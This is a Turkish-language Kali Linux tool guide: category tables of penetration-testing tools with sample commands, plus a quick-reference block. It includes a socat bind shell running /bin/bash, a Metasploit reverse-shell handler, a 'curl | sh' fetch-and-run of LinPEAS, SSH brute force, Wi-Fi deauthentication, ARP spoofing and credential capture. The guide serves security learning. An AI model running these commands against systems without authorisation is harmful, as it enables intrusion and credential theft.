# 🧰 Araçlar Rehberi

> Kali Linux'taki 600+ araç arasından en çok kullanılanların kategori bazlı özeti, hızlı referans tabloları ve kullanım ipuçları.

---

## 📊 Araç Kategorisi Haritası

```text
Bilgi Toplama      → Nmap, theHarvester, Maltego, Recon-ng, Shodan
Zafiyet Tarama     → Nessus, OpenVAS, Nikto, searchsploit
Web Güvenliği      → Burp Suite, SQLMap, Gobuster, ffuf, OWASP ZAP
Exploitation       → Metasploit, searchsploit, msfvenom
Password           → Hashcat, John, Hydra, Medusa, CeWL
Ağ Saldırısı       → Wireshark, Responder, Bettercap, Ettercap
Kablosuz           → Aircrack-ng, Wifite, Kismet, Reaver
Post-Exploitation  → Meterpreter, CrackMapExec, Impacket, BloodHound
Sosyal Müh.        → SET, Gophish, BeEF
Tersine Müh.       → Ghidra, Radare2, GDB+pwndbg, FLOSS
Adli Bilişim       → Autopsy, Volatility, TSK, Foremost
Parola Yönetimi    → keepassxc
```

---

## 🔍 Bilgi Toplama

| Araç | Komut | Amaç |
|------|-------|------|
| Nmap | `nmap -sV -sC hedef` | Port + versiyon tarama |
| theHarvester | `theHarvester -d hedef.com -b all` | Email + subdomain |
| Sublist3r | `sublist3r.py -d hedef.com` | Subdomain bulma |
| Amass | `amass enum -d hedef.com` | Kapsamlı subdomain |
| Shodan CLI | `shodan host IP` | İnternet cihaz bilgisi |
| Maltego | GUI | İlişki haritası |
| Recon-ng | `recon-ng` | Framework |
| whois | `whois hedef.com` | Domain kayıt |
| dig | `dig hedef.com ANY` | DNS sorgulama |
| dnsenum | `dnsenum hedef.com` | DNS keşfi |

---

## 🌐 Web Güvenliği

| Araç | Komut | Amaç |
|------|-------|------|
| Burp Suite | `burpsuite` | HTTP proxy + scanner |
| SQLMap | `sqlmap -u "URL?id=1"` | SQL injection |
| Gobuster | `gobuster dir -u URL -w wordlist` | Dizin tarama |
| ffuf | `ffuf -w wordlist -u URL/FUZZ` | Web fuzzing |
| Nikto | `nikto -h hedef.com` | Web sunucu zafiyeti |
| WPScan | `wpscan --url hedef.com` | WordPress tarama |
| OWASP ZAP | `zaproxy` | Web uygulama tarama |
| wafw00f | `wafw00f hedef.com` | WAF tespiti |
| whatweb | `whatweb hedef.com` | Web teknoloji tespiti |

---

## 💥 Exploitation

| Araç | Komut | Amaç |
|------|-------|------|
| Metasploit | `msfconsole` | Exploitation framework |
| msfvenom | `msfvenom -p windows/x64/...` | Payload üretimi |
| searchsploit | `searchsploit apache 2.4` | Exploit arama |
| CrackMapExec | `crackmapexec smb IP` | SMB saldırı |
| Impacket | `secretsdump.py ...` | Windows protokolleri |
| Evil-WinRM | `evil-winrm -i IP -u user -H hash` | PS Remoting |

---

## 🔑 Parola Kırma

| Araç | Komut | Amaç |
|------|-------|------|
| Hashcat | `hashcat -m 1000 hash.txt rockyou.txt` | GPU hash kırma |
| John | `john --wordlist=rockyou.txt hash.txt` | CPU hash kırma |
| Hydra | `hydra -l admin -P list.txt ssh://IP` | Online brute-force |
| Medusa | `medusa -h IP -u admin -P list.txt -M ssh` | Online brute-force |
| CeWL | `cewl http://hedef.com -w wordlist.txt` | Wordlist oluştur |
| Crunch | `crunch 6 8 abc123 -o list.txt` | Özel wordlist |

---

## 📡 Ağ Araçları

| Araç | Komut | Amaç |
|------|-------|------|
| Wireshark | `wireshark` | Paket analizi GUI |
| tcpdump | `tcpdump -i eth0 -w out.pcap` | Paket yakalama |
| Responder | `responder -I eth0` | LLMNR zehirleme |
| Bettercap | `bettercap -iface eth0` | MITM framework |
| Ettercap | `ettercap -T -q -i eth0` | MITM |
| arpspoof | `arpspoof -i eth0 -t TARGET GW` | ARP zehirleme |
| netcat | `nc -lvnp 4444` | Ağ swiss knife |
| socat | `socat TCP-LISTEN:4444,fork EXEC:/bin/bash` | Gelişmiş netcat |

---

## 📶 Kablosuz

| Araç | Komut | Amaç |
|------|-------|------|
| airmon-ng | `airmon-ng start wlan0` | Monitor mode |
| airodump-ng | `airodump-ng wlan0mon` | Ağ tarama |
| aireplay-ng | `aireplay-ng -0 10 -a BSSID wlan0mon` | Deauth |
| aircrack-ng | `aircrack-ng -w rockyou.txt cap.cap` | WPA kırma |
| Wifite | `wifite --wpa` | Otomatik WiFi saldırı |
| Reaver | `reaver -i wlan0mon -b BSSID -vv` | WPS brute-force |
| Kismet | `kismet` | Kablosuz IDS |

---

## 🔬 Tersine Mühendislik & Debug

| Araç | Komut | Amaç |
|------|-------|------|
| Ghidra | `ghidra` | Decompiler + disassembler |
| Radare2 | `r2 program` | Analiz framework |
| GDB | `gdb ./program` | Debugger |
| pwndbg | GDB plugin | Gelişmiş GDB |
| strings | `strings program` | String çıkarma |
| binwalk | `binwalk dosya` | Gömülü dosya tespiti |
| strace | `strace ./program` | Sistem çağrıları |
| ltrace | `ltrace ./program` | Kütüphane çağrıları |
| FLOSS | `floss malware.exe` | Gizlenmiş stringler |

---

## 🦠 Malware Analizi

| Araç | Komut | Amaç |
|------|-------|------|
| YARA | `yara rules.yar malware.exe` | İmza tarama |
| pefile | `python3 -c "import pefile..."` | PE analizi |
| olevba | `olevba dosya.doc` | VBA makro |
| pdf-parser | `pdf-parser.py dosya.pdf` | PDF analizi |
| exiftool | `exiftool dosya` | Metadata |
| foremost | `foremost -i disk.img -o /out/` | Dosya kurtarma |

---

## 🔑 Hızlı Referans — En Sık Kullanılan Komutlar

```bash
# Canlı host keşfi
sudo nmap -sn 192.168.1.0/24

# Hızlı port tarama
sudo nmap -sS -T4 --open -p- hedef.com

# Web dizin tarama
gobuster dir -u http://hedef.com -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php,html,txt

# SQL Injection
sqlmap -u "http://hedef.com/?id=1" --dbs

# Reverse shell dinleyici
nc -lvnp 4444
# veya
sudo msfconsole -q -x "use multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST eth0; set LPORT 4444; run"

# Python HTTP sunucu
python3 -m http.server 8080

# Hash kırma
hashcat -m 1000 hash.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# SSH brute-force
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.10 -t 4

# Tüm ağ SMB tarama
crackmapexec smb 192.168.1.0/24

# Linux privesc enum
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh

# Windows privesc enum
.\winPEASx64.exe
```

---

## 🔧 Araç Güncelleme

```bash
# Tüm sistem güncelle
sudo apt update && sudo apt upgrade -y

# Belirli araç güncelle
sudo apt install --only-upgrade metasploit-framework

# pip araçları güncelle
pip3 install --upgrade impacket
pip3 install --upgrade volatility3

# Go araçları
go install github.com/OJ/gobuster/v3@latest

# GitHub'dan güncelle
cd /opt/SecLists && git pull
cd /opt/PEASS-ng && git pull
```

---

## 🎯 Özet

```diff
+ Nmap → İlk tarama aracı, her işe yarar
+ Burp Suite → Web testinin kalbi
+ Metasploit → Exploitation framework'ünün standardı
+ Hashcat GPU ile hash kırmada rakipsiz
+ Responder iç ağda credential yakalama için şart
+ LinPEAS/WinPEAS privesc için otomatik keşif
+ CrackMapExec ağ geneli kimlik doğrulama testi
+ Araçları öğrenmek yetmez — ne zaman kullanacağını bil
```
